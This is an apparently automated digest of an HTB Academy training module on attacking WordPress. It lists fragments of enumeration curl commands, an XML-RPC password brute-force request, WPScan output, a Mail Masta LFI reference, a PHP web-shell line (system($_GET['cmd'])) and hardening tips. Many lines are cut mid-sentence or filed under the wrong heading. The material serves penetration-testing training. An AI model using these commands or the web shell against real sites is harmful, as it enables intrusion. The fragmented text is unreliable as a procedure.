# HTB Academy Module: 19 Hacking WordPress

**Source:** 19_Hacking_WordPress.txt
**Size:** 41602 chars

## Techniques
- enumeration techniques to uncover misconfigurations and vulnerabilities, and walk through a
- These directories and files should be carefully enumerated as they may lead to contain
- version number. We can use a variety of methods to discover the version number manually.
- have to send requests to the server actively to enumerate them. We can do this by sending a
- wfuzz or WPScan, which automate the process.
- Armed with this list, we may be able to guess default credentials or perform a brute force
- There are two methods for performing manual username enumeration.
- First Method
- The first method is reviewing posts to uncover the ID assigned to the user and their
- Second Method
- The second method requires interaction with the JSON endpoint, which allows us to obtain a
- Once we are armed with a list of valid users, we can mount a password brute-forcing attack
- curl -X POST -d "<methodCall><methodName>wp.getUsersBlogs</methodName>
- PASSWORD</value></param></params></methodCall>"
- <methodResponse>
- </methodResponse>
- </param></params></methodCall>" http://blog.inlanefreight.com/xmlrpc.php
- These last few sections introduced several methods for performing manual enumeration
- against a WordPress instance. It is essential to understand manual methods before
- assessing. A solid understanding of manual enumeration methods will also assist with
- aspects of the site or are we just interested in creating a user list to use in a brute force
- The --enumerate flag is used to enumerate various components of the WordPress
- application such as plugins, themes, and users. By default, WPScan enumerates vulnerable
- to restrict enumeration to specific components. For example, all plugins can be enumerated
- using the arguments --enumerate ap. Let's run a normal enumeration scan against a
- wpscan --url http://blog.inlanefreight.com --enumerate --api-token
- [+] Enumerating Vulnerable Plugins (via Passive Methods)
- [+] Enumerating Users (via Passive and Aggressive Methods)
- | Author Id Brute Forcing - Author Pattern (Aggressive Detection)
- WPScan uses various passive and active methods to determine versions and vulnerabilities,

## Tools
- or use cURL along with grep from the command line to filter for this information.
- curl -s -X GET http://blog.inlanefreight.com | grep '<meta
- manually by inspecting the page source or filtering for the information using cURL and other
- curl -s -X GET http://blog.inlanefreight.com | sed 's/href=/\n/g' | sed
- curl -I -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-masta
- curl -I -X GET http://blog.inlanefreight.com/wp-content/plugins/someplugin
- wfuzz or WPScan, which automate the process.
- We can also view the directory listing using cURL and convert the HTML output to a nice
- curl -s -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-
- This can also be done with cURL from the command line. The HTTP response in the below
- curl -s -I http://blog.inlanefreight.com/?author=1
- The above cURL request then redirects us to the user's profile page or the main login page.
- curl -s -I http://blog.inlanefreight.com/?author=100
- curl http://blog.inlanefreight.com/wp-json/wp/v2/users | jq
- + 1 From the last cURL command, what user name is assigned to User ID 2?
- cURL - POST Request
- curl -X POST -d "<methodCall><methodName>wp.getUsersBlogs</methodName>
- WPScan Overview
- Using WPScan
- WPScan is an automated WordPress scanner and enumeration tool. It determines if the
- gem install wpscan
- Once the installation completes, we can issue a command such as wpscan --hh to verify
- wpscan --hh
- WordPress Security Scanner by the WPScan Team
- @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
- Usage: wpscan [options]
- WPScan can pull in vulnerability information from external sources to enhance our scans.
- We can obtain an API token from WPVulnDB, which is used by WPScan to scan for
- token from the users page. This token can then be supplied to WPScan using the --api-
- Review the various WPScan options using the below Parrot instance by opening a shell and

## Payloads
- <?php
- sensitive data that could lead to remote code execution or exploitation of other
- or use cURL along with grep from the command line to filter for this information.
- curl -s -X GET http://blog.inlanefreight.com | grep '<meta
- manually by inspecting the page source or filtering for the information using cURL and other
- curl -s -X GET http://blog.inlanefreight.com | sed 's/href=/\n/g' | sed
- curl -I -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-masta
- curl -I -X GET http://blog.inlanefreight.com/wp-content/plugins/someplugin
- We can also view the directory listing using cURL and convert the HTML output to a nice
- curl -s -X GET http://blog.inlanefreight.com/wp-content/plugins/mail-
- This can also be done with cURL from the command line. The HTTP response in the below
- curl -s -I http://blog.inlanefreight.com/?author=1
- The above cURL request then redirects us to the user's profile page or the main login page.
- curl -s -I http://blog.inlanefreight.com/?author=100
- curl http://blog.inlanefreight.com/wp-json/wp/v2/users | jq
- + 1 From the last cURL command, what user name is assigned to User ID 2?
- cURL - POST Request
- curl -X POST -d "<methodCall><methodName>wp.getUsersBlogs</methodName>
- vulnerability and exploit proof of concepts (POC) and reports. The free plan allows up to 50
- | - https://www.exploit-db.com/exploits/40290/
- | [!] Title: Mail Masta 1.0 - Multiple SQL Injection
- | [!] Title: WP Google Review Slider <= 6.1 - Authenticated SQL Injection
- Exploiting a Vulnerable Plugin
- Masta plugin is known to be vulnerable to SQL Injection as well as Local File Inclusion (LFI).
- The report output also contains URLs to PoCs, which provide information on how to exploit
- Let's verify if the LFI can be exploited based on this exploit-db report. The exploit states that
- We can also validate this vulnerability using cURL on the command line.
- curl http://blog.inlanefreight.com/wp-content/plugins/mail-
- system($_GET['cmd']);
- called system(). This function will allow us to directly execute operating system commands

## Methodology
- processing tool such as Microsoft Word. Users can upload media directly from a media
- wp-activate.php is used for the email activation process when setting up a new
- wfuzz or WPScan, which automate the process.
- testing process, it is our responsibility to understand their impact on the systems we are
- Choose a theme and click on Select. Next, choose a non-critical file such as 404.php to

## Mitigations
- authentication keys and salts, and the database table prefix. This configuration file can
- /** Authentication Unique Keys and Salts */
- define( 'SECURE_AUTH_KEY', 'put your unique phrase here' );
- define( 'AUTH_SALT', 'put your unique phrase here' );
- define( 'SECURE_AUTH_SALT', 'put your unique phrase here' );
- define( 'LOGGED_IN_SALT', 'put your unique phrase here' );
- define( 'NONCE_SALT', 'put your unique phrase here' );
- such as certificates, fonts, JavaScript files, and widgets.
- content/plugins/mail-masta/lib/jquery.validationEngine-en.js?ver=5.3.3'>
- content/plugins/mail-masta/lib/jquery.validationEngine.js?ver=5.3.3'>
- masta/lib/jquery.validationEngine-en.js?ver=5.3.3
- masta/lib/jquery.validationEngine.js?ver=5.3.3
- Cache-Control: no-cache, must-revalidate, max-age=0
- We can also validate this vulnerability using cURL on the command line.
- We have successfully validated the vulnerability using the data generated in the WPScan
- We can validate that we have achieved RCE by entering the URL into the web browser or
- SSL false no Negotiate SSL/TLS for outgoing
- Below are some best practices for preventing attacks against a WordPress site.
- plugins can be used as a Web Application Firewall (WAF), a malware scanner, monitoring,
- activity auditing, brute force attack prevention, and strong password enforcement for users.
- iThemes Security provides 30+ ways to secure and protect a WordPress site such as:
- Two-Factor Authentication (2FA)
- WordPress Salts & Security Keys
- Google reCAPTCHA
- The WAF identifies and blocks malicious traffic.
- Enforce strong passwords
- Enable and enforce two-factor authentication (2FA) for all users
- Limit login attempts to prevent password brute-forcing attacks

